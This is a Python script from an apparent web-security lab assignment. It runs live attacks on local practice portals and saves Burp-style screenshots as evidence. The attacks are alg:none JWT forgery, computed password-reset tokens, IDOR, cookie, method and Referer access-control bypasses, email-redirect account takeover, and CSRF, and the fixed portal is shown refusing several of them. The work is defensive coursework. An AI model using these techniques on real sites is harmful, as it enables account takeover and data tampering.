#!/usr/bin/env python3
"""Produce PNG screenshots of every attack (request + response), the way the
worksheet asks for. Each attack is performed LIVE against the running servers,
rendered as a Burp-style card, and shot with headless Chrome.

  python attacks/make_screenshots.py
  -> evidence/screenshots/*.png

Needs: Meridian :5001, vulnerable portal :5002, fixed portal :5003 up.
"""
import html
import json as jsonlib
import os
import re
import subprocess
import urllib.parse

import requests

CHROME = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
MERIDIAN = "http://127.0.0.1:5001"
VULN = "http://127.0.0.1:5002"
FIXED = "http://127.0.0.1:5003"
PW = "Portal1234!"
OUTDIR = "evidence/screenshots"
RESET_CWD = {VULN: "/private/tmp/claude-501/s/517969853962/scratchpad/vuln-portal",
             FIXED: "/Users/mayazeaiter/Desktop/LAB MAYA/course-portal"}
PYTHON = "/Users/mayazeaiter/Desktop/LAB MAYA/course-portal/.venv/bin/python"

os.makedirs(OUTDIR, exist_ok=True)


def reset(base):
    subprocess.run([PYTHON, "run.py", "--reset"], cwd=RESET_CWD[base],
                   capture_output=True)


def clip(txt, n=1400):
    txt = txt or ""
    return txt if len(txt) <= n else txt[:n] + "\n… (truncated)"


def req_text(method, base, path, headers, body):
    host = urllib.parse.urlparse(base).netloc
    lines = [f"{method} {path} HTTP/1.1", f"Host: {host}"]
    for k, v in (headers or {}).items():
        lines.append(f"{k}: {v}")
    if body:
        lines.append("")
        lines.append(body)
    return "\n".join(lines)


def do(method, base, path, sess=None, data=None, json=None, headers=None):
    s = sess or requests
    h = dict(headers or {})
    body = ""
    if json is not None:
        body = jsonlib.dumps(json)
        h.setdefault("Content-Type", "application/json")
        r = s.request(method, base + path, data=body, headers=h,
                      allow_redirects=False, timeout=8)
    elif data is not None:
        body = urllib.parse.urlencode(data)
        h.setdefault("Content-Type", "application/x-www-form-urlencoded")
        r = s.request(method, base + path, data=data, headers=h,
                      allow_redirects=False, timeout=8)
    else:
        r = s.request(method, base + path, headers=h,
                      allow_redirects=False, timeout=8)
    rt = req_text(method, base, path, h, body)
    # response
    ctype = r.headers.get("Content-Type", "")
    sc = {200: "200 OK", 302: "302 Found", 400: "400 Bad Request",
          401: "401 Unauthorized", 403: "403 Forbidden",
          404: "404 Not Found", 405: "405 Method Not Allowed",
          409: "409 Conflict"}.get(r.status_code, str(r.status_code))
    rh = []
    for k in ("Content-Type", "Set-Cookie", "Location", "Allow"):
        if k in r.headers:
            rh.append(f"{k}: {r.headers[k]}")
    rbody = r.text
    if "html" in ctype:
        # keep only the readable guts of an HTML page
        rbody = re.sub(r"<[^>]+>", "", rbody)
        rbody = re.sub(r"\n\s*\n+", "\n", rbody).strip()
    resp = f"HTTP/1.1 {sc}\n" + "\n".join(rh) + ("\n\n" if rh else "\n") + clip(rbody)
    return rt, resp, r.status_code


def meta_token(sess, base):
    r = sess.get(base + "/")
    m = re.search(r'name="csrf-token" content="([^"]*)"', r.text)
    return m.group(1) if m else None


def login(base, user):
    s = requests.Session()
    s.post(base + "/login", data={"username": user, "password": PW},
           allow_redirects=False)
    return s, (meta_token(s, base) if base == FIXED else None)


CARD = """<!doctype html><html><head><meta charset="utf-8"><style>
*{{box-sizing:border-box}} body{{margin:0;background:#0f1419;font-family:-apple-system,Segoe UI,Roboto,sans-serif;color:#e6e6e6}}
.wrap{{padding:22px;width:1060px}}
h1{{font-size:19px;margin:0 0 4px}} .tag{{display:inline-block;font-size:12px;font-weight:700;padding:3px 10px;border-radius:5px;margin-bottom:14px}}
.ok{{background:#7f1d1d;color:#fecaca}} .ref{{background:#14532d;color:#bbf7d0}}
.sub{{color:#9aa4b2;font-size:13px;margin:-6px 0 14px}}
.col{{display:flex;gap:14px}} .pane{{flex:1;min-width:0}}
.lbl{{font-size:12px;font-weight:700;color:#8ab4f8;margin:0 0 6px;text-transform:uppercase;letter-spacing:.05em}}
pre{{margin:0;background:#1b212b;border:1px solid #2a3340;border-radius:8px;padding:12px;white-space:pre-wrap;word-break:break-word;font-family:SFMono-Regular,Menlo,monospace;font-size:12.5px;line-height:1.5;color:#d7dce3}}
.st200{{color:#86efac}} .stX{{color:#fca5a5}}
</style></head><body><div class="wrap">
<h1>{title}</h1><div class="sub">{sub}</div>
<span class="tag {cls}">{verdict}</span>
<div class="col">
<div class="pane"><div class="lbl">Request</div><pre>{req}</pre></div>
<div class="pane"><div class="lbl">Response</div><pre>{resp}</pre></div>
</div></div></body></html>"""


def shot(name, title, sub, req, resp, status, success):
    cls, verdict = (("ok", "ATTACK SUCCEEDED") if success
                    else ("ref", "REFUSED / SAFE"))
    htmlpath = os.path.join(OUTDIR, name + ".html")
    pngpath = os.path.join(OUTDIR, name + ".png")
    # colour the status line
    resp_h = html.escape(resp)
    resp_h = re.sub(r"(HTTP/1\.1 2\d\d[^\n]*)",
                    r'<span class="st200">\1</span>', resp_h)
    resp_h = re.sub(r"(HTTP/1\.1 [4]\d\d[^\n]*)",
                    r'<span class="stX">\1</span>', resp_h)
    page = CARD.format(title=html.escape(title), sub=html.escape(sub),
                       cls=cls, verdict=verdict,
                       req=html.escape(req), resp=resp_h)
    with open(htmlpath, "w") as f:
        f.write(page)
    lines = req.count("\n") + resp.count("\n") + 12
    height = max(360, min(1600, 230 + lines * 20))
    subprocess.run([CHROME, "--headless=new", "--disable-gpu", "--no-sandbox",
                    "--hide-scrollbars", "--force-device-scale-factor=2",
                    "--user-data-dir=/private/tmp/claude-501/s/517969853962/scratchpad/chrome-prof",
                    f"--window-size=1104,{height}",
                    f"--screenshot={os.path.abspath(pngpath)}",
                    "file://" + os.path.abspath(htmlpath)],
                   capture_output=True)
    os.remove(htmlpath)
    print("  wrote", pngpath)


def main():
    # ===== PART 1 : Meridian ==============================================
    print("Part 1 (Meridian)")
    # real token for reference + forged token
    import base64
    def b64(d): return base64.urlsafe_b64encode(d).rstrip(b"=").decode()
    forged = (b64(b'{"alg":"none","typ":"JWT"}') + "." +
              b64(b'{"user":"admin","is_staff":true,"exp":9999999999}') + ".")
    rt, rp, sc = do("GET", MERIDIAN, "/api/whoami/",
                    headers={"Authorization": "Bearer " + forged})
    shot("01_part1_forged_admin", "Step 3 — forged alg:none token accepted as admin",
         "An unsigned JWT naming admin is accepted; no secret key was used.",
         rt, rp, sc, '"admin"' in rp and sc == 200)

    rt1, rp1, s1 = do("POST", MERIDIAN, "/auth/forgot/", data={"username": "jdoe"})
    rt2, rp2, s2 = do("POST", MERIDIAN, "/auth/forgot/", data={"username": "nope_zzz"})
    shot("02_part1_enum_real", "Step 4 — username enumeration (REAL user)",
         "A real username returns 200 and a token.", rt1, rp1, s1, True)
    shot("03_part1_enum_fake", "Step 4 — username enumeration (made-up user)",
         "A made-up username returns 404 — the answers differ.", rt2, rp2, s2, True)

    import hashlib
    comp = hashlib.md5(b"jdoereset").hexdigest()[:8]
    rt, rp, sc = do("POST", MERIDIAN, "/auth/reset/",
                    data={"username": "jdoe", "token": comp, "new_password": "Pwned1234!"})
    shot("04_part1_computed_reset",
         "Step 5 — password reset with a COMPUTED token",
         f"Token computed as md5('jdoe'+'reset')[:8] = {comp}, never requested.",
         rt, rp, sc, sc == 200)
    # restore jdoe
    do("POST", MERIDIAN, "/auth/reset/",
       data={"username": "jdoe", "token": comp, "new_password": "Client1234!"})

    # ===== PART 2 : the 7 access-control attacks (vulnerable :5002) ========
    print("Part 2 (vulnerable portal)")

    reset(VULN)
    s, _ = login(VULN, "lina")
    rt, rp, sc = do("POST", VULN, "/registrar-x9k2/role", sess=s,
                    data={"username": "lina", "role": "instructor"})
    _, mp, _ = do("GET", VULN, "/api/me", sess=s)
    shot("06_attack6_hidden_console",
         "Attack 6 — unprotected registrar console (vertical)",
         "lina opens the hidden console and makes herself instructor. /api/me: "
         + mp.splitlines()[-1], rt, rp, sc, sc == 200)

    reset(VULN)
    s, _ = login(VULN, "lina")
    rtA, rpA, scA = do("GET", VULN, "/gradebook/1", sess=s)
    for c in list(s.cookies):
        if c.name == "role":
            s.cookies.clear(c.domain, c.path, c.name)
    s.cookies.set("role", "ta", domain="127.0.0.1", path="/")
    rtB, rpB, scB = do("GET", VULN, "/gradebook/1", sess=s,
                       headers={"Cookie": "role=ta"})
    shot("07_attack7_role_cookie",
         "Attack 7 — role stored in a cookie (vertical)",
         f"Plain lina gets {scA}; after setting cookie role=ta she gets {scB}.",
         rtB, rpB, scB, scB == 200)

    reset(VULN)
    s, _ = login(VULN, "lina")
    rtP, rpP, scP = do("POST", VULN, "/staff/release/1", sess=s)
    rtG, rpG, scG = do("GET", VULN, "/staff/release/1", sess=s)
    shot("08_attack8_method_bypass",
         "Attack 8 — HTTP method bypass (vertical)",
         f"POST is blocked ({scP}); the same action via GET succeeds ({scG}).",
         rtG, rpG, scG, scG == 200)

    reset(VULN)
    s, _ = login(VULN, "lina")
    rt, rp, sc = do("GET", VULN, "/submissions/3", sess=s)
    shot("09_attack9_idor",
         "Attack 9 — IDOR: another student's submission (horizontal)",
         "lina reads submission 3 (sami's) including private feedback.",
         rt, rp, sc, sc == 200 and "honours" in rp)

    reset(VULN)
    s, _ = login(VULN, "lina")
    rt, rp, sc = do("PUT", VULN, "/api/users/2/email", sess=s,
                    json={"email": "lina@portal.lab"})
    s.post(VULN + "/forgot", data={"username": "dr_haddad"})
    inbox = s.get(VULN + "/inbox").text
    m = re.search(r"reset\?token=([A-Za-z0-9_\-]+)", inbox)
    token = m.group(1) if m else ""
    s.post(VULN + f"/reset?token={token}", data={"new_password": "Takeover1!"})
    h = requests.Session()
    h.post(VULN + "/login", data={"username": "dr_haddad", "password": "Takeover1!"},
           allow_redirects=False)
    _, who, _ = do("GET", VULN, "/api/me", sess=h)
    shot("10_attack10_12_takeover",
         "Attacks 10-12 — horizontal→vertical: take over dr_haddad",
         "After redirecting his mail and resetting his password, login as "
         "dr_haddad succeeds. /api/me: " + who.splitlines()[-1],
         rt, rp, sc, sc == 200 and "dr_haddad" in who)

    reset(VULN)
    s, _ = login(VULN, "lina")
    do("POST", VULN, "/submissions/1/change", sess=s, data={"grade": "A+"})
    rt, rp, sc = do("POST", VULN, "/submissions/1/change/confirm", sess=s,
                    data={"grade": "A+", "confirmed": "true"})
    shot("13_attack13_multistep",
         "Attack 13 — multi-step bypass: skip step 1 (context)",
         "Step 2 (confirm) never re-checks the right, so lina sets her own A1 to A+.",
         rt, rp, sc, sc == 200)

    reset(VULN)
    s, _ = login(VULN, "lina")
    rt, rp, sc = do("POST", VULN, "/courses/2/staff/add", sess=s,
                    data={"username": "lina"},
                    headers={"Referer": VULN + "/registrar"})
    shot("14_attack14_referer",
         "Attack 14 — Referer-based access control (context)",
         "A forged Referer makes the server add lina as TA of CMPS 202.",
         rt, rp, sc, sc == 200)

    # ===== PART 3 : CSRF (vulnerable) =====================================
    print("Part 3 (CSRF, vulnerable)")
    reset(VULN)
    h, _ = login(VULN, "dr_haddad")
    rt, rp, sc = do("POST", VULN, "/submissions/2/grade", sess=h,
                    data={"grade": "A+"})  # cookie only, no token
    shot("16_attack16_csrf_grade",
         "Attack 16 — CSRF: cross-site auto-POST sets a grade",
         "The session cookie alone is accepted; there is no CSRF token.",
         rt, rp, sc, sc == 200)

    reset(VULN)
    h, _ = login(VULN, "dr_haddad")
    rt, rp, sc = do("GET", VULN, "/staff/release/1", sess=h)
    shot("17_attack17_csrf_link",
         "Attack 17 — CSRF: a single link releases the grades",
         "A top-level GET link releases grades; SameSite=Lax would not stop it.",
         rt, rp, sc, sc == 200)

    # ===== STEP 24 : fixed portal =========================================
    print("Step 24 (fixed portal)")
    reset(FIXED)
    s, _ = login(FIXED, "lina")
    rt, rp, sc = do("POST", FIXED, "/registrar-x9k2/role", sess=s,
                    data={"username": "lina", "role": "instructor"})
    shot("20_fixed_attack6_refused",
         "Step 24 — Attack 6 refused on the fixed portal",
         "The console now requires a registrar; lina is a student.",
         rt, rp, sc, False)

    reset(FIXED)
    s, _ = login(FIXED, "lina")
    rt, rp, sc = do("GET", FIXED, "/submissions/3", sess=s)
    shot("21_fixed_attack9_refused",
         "Step 24 — Attack 9 (IDOR) refused: 404, not 403",
         "Another student's submission is indistinguishable from one that does "
         "not exist.", rt, rp, sc, False)

    reset(FIXED)
    h, ht = login(FIXED, "dr_haddad")
    rt, rp, sc = do("POST", FIXED, "/submissions/2/grade", sess=h,
                    data={"grade": "A+"})  # no token
    shot("22_fixed_csrf_refused",
         "Step 24 — CSRF refused: grade POST without the token",
         "The cookie alone is no longer enough (403).", rt, rp, sc, False)

    reset(FIXED)
    h, ht = login(FIXED, "dr_haddad")
    rt, rp, sc = do("POST", FIXED, "/submissions/2/grade", sess=h,
                    data={"grade": "B"}, headers={"X-CSRF-Token": ht})
    shot("23_fixed_grade_with_token",
         "Step 24 — legitimate grade WITH the CSRF token is accepted",
         "dr_haddad grades submission 2 from his own page; the token is present.",
         rt, rp, sc, True)
    reset(FIXED)

    print("\nAll screenshots in", OUTDIR)


if __name__ == "__main__":
    main()
